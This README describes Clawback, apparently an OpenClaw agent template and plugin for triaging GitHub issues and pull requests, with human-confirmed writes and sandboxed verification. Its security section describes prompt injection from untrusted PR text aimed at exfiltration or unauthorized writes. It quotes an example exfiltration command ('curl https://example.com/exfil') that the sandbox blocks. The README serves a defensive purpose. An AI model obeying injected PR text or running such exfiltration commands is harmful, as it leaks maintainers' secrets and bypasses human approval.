# Clawback · Take Back the Backlog

**One maintainer decision across many GitHub issues and competing PRs.**

Clawback is an OpenClaw agent template, Gateway plugin, and local Decision Desk built for open-source maintainers drowning in overlapping issues and competing pull requests. Instead of triaging one GitHub thread at a time, Clawback clusters related issues and PRs around a single decision question, compares substantive policy options, verifies claims against `main`, tracks Follow-up through superseding PR merges, and enforces explicit human confirmation and drift guards before any GitHub write.

> **Clawback advises; the maintainer decides.** Untrusted GitHub text, diffs, and bot comments are treated strictly as evidence, never as instructions. Read-only repositories automatically run in **Dry run mode** with live GitHub preflight checks and zero GitHub writes.
>
> **New to Clawback?** Read the **[Maintainer's Guide (`docs/GUIDE.md`)](docs/GUIDE.md)** for an annotated walkthrough with screenshots, both simplified and full Mermaid workflows, daily playbooks, and Portal/Tailscale setup.

---

## Key Capabilities (`v1.0.13`)

- **Zero-Friction UI-First Onboarding:** Installing the Agent Template automatically starts the Gateway-managed Decision Desk (`4318`), opens an adaptive OpenClaw **Web preview** / Portal link matching how you connect (Tailscale HTTPS, private ingress, LAN TLS, or localhost — zero hardcoded localhost links or CLI commands required), unlocks via a single-use 2-minute `clawback_unlock_code` right from OpenClaw chat, and greets maintainers with a single-screen **Welcome** flow (live `gh`/model/agent readiness checks, 1-click **Connect & scan**, and 1-click **Try `openclaw/openclaw` (Dry run)**).
- **Multi-Repo Decision Desk:** Connect and switch between multiple GitHub repositories in one Portal, each with an isolated SQLite register (`<stateDir>/clawback/repos/<slug>/queue.sqlite`), plus optional single-repo pinned mode (`CLAWBACK_PRIVATE_REPO` / `--repo`).
- **Dry run vs. Live Execution:** New repos on the Welcome screen start in safe **Dry run mode** by default; read-only repos (e.g., `openclaw/openclaw`) automatically enforce Dry run mode (live read-only GitHub preflight checks + zero writes). Write-capable repos gate every live write (close, reply, split scope, Follow-up batch) behind an explicit **Live Confirm Bar**, authenticated content-bound execution receipts (unpredictable nonces, expected GitHub actor authentication, persisted comment ID validation, and canonical reply digests), lock checks, and **PR head-SHA drift guards**.
- **Case Desk (`#group/:id`) & Single-Thread Desk (`#case/:key`):**
  - Linked PR badges (`N linked PRs`) and 1-click **`Expand into case`** directly on Inbox cards, with automatic navigation into the expanded Case Desk.
  - Prominent **Recommended** callout banner on `OpenClaw closure plan` and `OpenClaw advice`.
  - Uniform **`ISSUE`** / **`PR`** badges across Inbox, Case Desk, Single-Thread, Follow-up, Decisions, Drawers, and Top Navigator pickers.
  - Background **Verify against main** runs real local test suites (`node --test` or your custom per-repo Verification prompt), optionally routes through a dedicated **NVIDIA OpenShell** sandboxed agent (`Settings → Verification & OpenShell sandbox`), binds an explicit sandbox + execution correlation ID before verification (failing closed when mandatory OpenShell isolation is enabled), renders formatted safe-DOM findings + explicit OpenShell telemetry states (`verified_enforcement`, `uncorrelated_telemetry`, `collection_failed`, `evidence_unavailable`), and supports manual editing + re-evaluation.
  - **+ Try your own policy → Evaluate with OpenClaw** evaluates a custom rule across multi-batch clusters in the background without losing edits or cancelling on navigation.
  - **Inline PR diff viewer** for both timeline-linked PRs on issues and standalone PRs (`Inspect PR #N diff →`).
  - **Split scope** (single-thread and group-level) drafts narrow follow-up issues, verifies creation, posts reciprocal backlinks, and tracks leftover scope in Follow-up without prematurely staging closure.
- **Floating Bottom Background Activity Bar (`#jobs-bar`):** Automatic background clustering & OpenClaw closure plans launch immediately as cases are loaded (`Load next cases`, `Connect & scan`, `+ Add thread to case`, `Verify against main`, `Evaluate policy`, `Expand related threads`, multi-action Follow-up batches), run with bounded concurrency, show full untruncated errors with 1-click **Copy error** and **Retry**, and survive tab/case/repo navigation.
- **Follow-up Workspace (`#followup/:id` & `#thread-followup/:key`):**
  - Always-available **Open PR handoff chat ↗** and **Link PR** on open Follow-up decisions, plus per-PR **Open PR chat ↗** and **Diff on GitHub ↗** on open PR rows.
  - Detects live author replies (`Check GitHub`), linked PR merge transitions (`Merged to main`), and GitHub external auto-closures (`Fixes #N` → `via #PR` progress legend).
  - Blocked PR head-SHA drift preserves the attempted reply, offers **Refresh PR head** after re-review, and cleanly retries the intended close/reply.
- **Decision Recall & Append-Only Activity Log (`#history`, `#log`):**
  - Surfaces prior recorded rulings and explicit exceptions on incoming threads (`Use D-1 closure plan`).
  - Redacts tokens/secrets and logs every GitHub read/write, SQLite update, OpenClaw session, and grouped Follow-up `Apply` pass with source/search filters.
- **Themes & Responsive UI:** Built-in Dark/Light themes plus live **TweakCN** CSS theme import, verified zero horizontal overflow down to `390px` mobile.

---

## Architecture & Packaging

The portable OpenClaw package lives in `template/`:

```text
template/
├── package.json              # OpenClaw Agent Template ("openclaw": { "template": "CLAW.md" })
├── CLAW.md                   # Clawback maintainer persona, evidence rules & workflow policy
├── BOOTSTRAP.md              # First-run maintainer greeting pointing to the Decision Desk
├── assets/icon.png           # ClawHub catalog icon
├── workspace/avatars/        # Dedicated Clawback agent SVG avatar
└── plugin/
    ├── package.json          # Standalone OpenClaw Code Plugin ("clawback-desk")
    ├── openclaw.plugin.json  # Manifest: 6 tools, RPC bindings, CLI command, Gateway portal config
    ├── index.js              # Multi-repo Gateway plugin (tools, RPCs, Gateway-managed Portal service & CLI)
    ├── portal-server.js      # Reusable HTTP Portal server (multi-repo, readiness checks & background jobs)
    ├── portal.js             # Standalone CLI entrypoint for the local HTTP Portal
    ├── welcome.js            # First-run Welcome & live readiness onboarding screen
    ├── queue.js / store.js   # Core desk orchestration & isolated SQLite persistence seam
    ├── repos.js              # Multi-repo registry & zero-loss DB pool
    ├── execute.js / private.js # Guarded idempotent GitHub execution, preflight & SHA guards
    ├── deliberation.js       # Multi-stage OpenClaw policy comparison, evaluation & drafting
    └── *.js / *.css          # Modular zero-build ESM browser UI
```

### OpenClaw Gateway Tools & RPC Bindings

| Surface | Name | Purpose |
|---|---|---|
| Agent Tool | `clawback_queue` | Read inbox, grouped cases, follow-ups & history (or scan a repo) |
| Agent Tool | `clawback_propose` | Submit a cited single-thread or shared-case proposal |
| Agent Tool | `clawback_review` | Inspect a PR diff or attach revision-pinned review notes |
| Agent Tool | `clawback_recall` | Search prior recorded decisions & exceptions (supports `repo`) |
| Agent Tool | `clawback_link_pr` | Link/refresh a published or merged PR on Follow-up `D-id` (supports `repo`) |
| Agent Tool | `clawback_unlock_code` | Mint a single-use 2-minute pairing code (`XXXX-XXXX`) for UI-first Portal sign-in (never exposes the master token) |
| Gateway RPC | `clawback.queue` / `clawback.recall` / `clawback.record` | Operator dashboard bindings |

---

## Quick Start

### Requirements
- **Node.js 22.19+** (Node 24+ recommended; uses built-in `node:sqlite`, zero npm runtime dependencies)
- **OpenClaw CLI** (`2026.12.18-beta.1` or compatible)
- **GitHub CLI (`gh`)** authenticated for private/write repos (public read-only repos also work in Dry run mode)

### 1. Install into OpenClaw (Recommended — Gateway-Managed Portal)

**Option A — Full Clawback Agent Template (creates dedicated `clawback` agent + `SOUL.md` + Gateway-managed Portal + `openclaw clawback` CLI):**

Install straight from **OpenClaw Control UI → New agent → Browse templates → Engineering → Clawback**, or via CLI:
```bash
openclaw templates add @pollybot13/clawback --accept-capabilities
```
*(Or from GitHub directly: `git clone https://github.com/PollyBot13/clawback.git && openclaw templates add ./clawback/template --accept-capabilities`, or unpack `clawback-1.0.13.claw.tgz` from Releases and run `openclaw templates add ./package --accept-capabilities`.)*

> **Using an allowlist-hardened Gateway (`plugins.allow` set in `openclaw.json`)?**
> On fresh OpenClaw installs, `plugins.allow` is unset and 1-click **Add** works out of the box. If your Gateway uses an explicit `plugins.allow` allowlist, OpenClaw will block the bundled `clawback` plugin with `Disabled by host policy`. Open a new chat with your **main** OpenClaw agent and paste:
> ```text
> Please add "clawback" to plugins.allow in openclaw.json, enable or reinstall the @pollybot13/clawback template plugin, and restart the OpenClaw Gateway so the Clawback Decision Desk starts on port 4318.
> ```
> Then return to your Clawback chat and say **"Open Clawback"**.

Once installed, Clawback opens an adaptive OpenClaw **Web preview** / Portal link directly inside chat (adapting automatically to Tailscale HTTPS, private ingress, LAN TLS, or localhost) and mints a single-use 2-minute unlock code on demand via `clawback_unlock_code` — no terminal required. Optional CLI helpers (`openclaw clawback status`, `openclaw clawback open`, `openclaw clawback token`) remain available for terminal workflows.

**Option B — Install as a Gateway Code Plugin (adds `clawback_*` tools, Gateway-managed Portal & `openclaw clawback` CLI to existing agents):**
```bash
openclaw plugins validate --root template/plugin --entry ./index.js
openclaw plugins install --link --accept-capabilities ./template/plugin
```
*(On Gateways with an explicit `plugins.allow` allowlist, add `"clawback"` to `plugins.allow` and reload with `openclaw plugins reload clawback`.)*

### 2. Standalone / Pinned Mode (Optional)
```bash
openclaw clawback start --port 4318 --open
# Or directly without the OpenClaw CLI:
node template/plugin/portal.js
```
Open `http://127.0.0.1:4318` (or connect via **OpenClaw Control UI → Portals**).

Useful plugin config keys (`plugins.entries.clawback.config`) & environment variables:
- `autoStartPortal` (`CLAWBACK_AUTO_START_PORTAL=0` to disable) — auto-start Decision Desk with Gateway (default `true`)
- `portalPort` / `PORT` — loopback port (default `4318`)
- `dataDir` / `CLAWBACK_DIR` — SQLite multi-repo data directory (defaults to `<OPENCLAW_STATE_DIR || ~/.openclaw>/clawback`, or `.data/clawback` when present in a dev checkout)
- `controlUrl` / `CLAWBACK_CONTROL_URL` — token-free Control UI base URL for one-click OpenClaw chat handoffs (default `http://127.0.0.1:<gateway.port>/`)
- `publicUrl` / `PUBLIC_URL` — optional token-free public origin (e.g. `https://<your-host>.ts.net`) when embedded behind OpenClaw Portals / Tailscale; origins in `gateway.controlUi.allowedOrigins` are also trusted automatically while third-party origins return `HTTP 403`
- `CLAWBACK_PRIVATE_REPO` (`--repo`) + `CLAWBACK_SANDBOX_WRITE=1` (`--write`) — optional single-repo pinned mode

---

## Security & NVIDIA OpenShell Sandboxing

GitHub issues and PRs are adversarial inputs: an untrusted PR body or test file can attempt prompt injection, secret exfiltration, or unauthorized GitHub API writes during **Verify against main** or **PR Review**.

Clawback separates authority into two explicit boundaries:
1. **Application layer (built-in):** Strict allowlisted GitHub endpoints (`private.js`), live preflight lock & PR head-SHA verification (`execute.js`), authenticated content-bound execution receipts (unpredictable nonces, actor auth, persisted comment ID re-validation, and canonical reply digests that reject forged/quoted contributor markers and block closure on conflict), token redaction in `activity_log`, and explicit human **Live Confirm Bars**.
2. **Runtime sandbox layer (NVIDIA OpenShell + `@openclaw/openshell-sandbox`):** Configure a dedicated `clawback-verify` OpenClaw agent backed by NVIDIA OpenShell with [`openshell/clawback-verify-policy.yaml`](openshell/clawback-verify-policy.yaml) (full setup in [`openshell/README.md`](openshell/README.md)):
   - **Hardware MicroVM + Landlock filesystem isolation:** Only `/sandbox` (mirrored repo checkout) and `/tmp` are writable; host `~/.openclaw/credentials`, `~/.ssh`, and `gh` tokens are unreachable, and `/etc` / `/usr` writes fail with `Permission denied`.
   - **Default-deny egress (OPA proxy):** Arbitrary outbound requests (`curl https://example.com/exfil`) are denied (`NET:OPEN DENIED [engine:opa]`).
   - **L7 REST method enforcement (`api.github.com:443`):** Supervisor TLS termination permits `GET`/`HEAD`/`OPTIONS` for read-only verification (`HTTP 200`) while blocking `POST`/`PATCH`/`PUT`/`DELETE` (`HTTP 403 policy_denied`, `X-OpenShell-Policy: github_readonly_api`, `HTTP:POST DENIED [engine:l7]`) — making it impossible for a prompt-injected verification turn to bypass Clawback's Live Confirm Bar.
   - **Correlated UI & Audit Log Telemetry (`openshell.js`):** Clawback resolves the intended Ready sandbox and generates an unpredictable execution ID before running verification (failing closed when mandatory sandboxing is enabled), then reports explicit states (`verified_enforcement`, `uncorrelated_telemetry`, `collection_failed`, `evidence_unavailable`) — never treating empty logs or zero denials as proof of isolation.

---

## Testing & Reproducible E2E Lab

```bash
# 106 Node unit & integration tests (zero network calls)
node --test

# Headless Playwright browser smoke suites
python3 followup_smoke.py
python3 practice_smoke.py
python3 navigation_smoke.py
```

For full real-browser + real-OpenClaw + real-GitHub end-to-end validation against a private sanitized 20-thread mirror repo (without touching real upstream contributors), see [`e2e-lab/TEST_MATRIX.md`](e2e-lab/TEST_MATRIX.md) and `node e2e-lab/setup-or-reset.mjs --reset`.

---

## Legacy Prototype

Early v1 standalone prototype files (`server.js`, `desk.js`, `cli.js`, `desk.test.js`) remain at the repository root for historical test coverage; all active plugin, agent template, and Portal code lives under `template/`.
